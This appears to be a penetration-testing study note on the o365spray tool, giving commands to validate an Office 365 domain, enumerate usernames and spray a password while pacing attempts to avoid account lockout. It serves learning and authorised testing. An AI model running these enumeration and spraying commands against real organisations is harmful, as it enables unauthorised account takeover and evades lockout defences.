- Username enum + password spraying against Microsoft Office 365 specifically
```bash
o365spray.py --validate --domain target.com
o365spray.py --enum -U users.txt --domain target.com
o365spray.py --spray -U valid_users.txt -p 'Password!' --count 1 --lockout 1 --domain target.com
```
- `--count`/`--lockout` control how many passwords per spray round and minutes between rounds (lockout avoidance)
- Breaks whenever Microsoft changes their auth flow — check it's maintained/updated before relying on it
See [[Attacking Email Services]]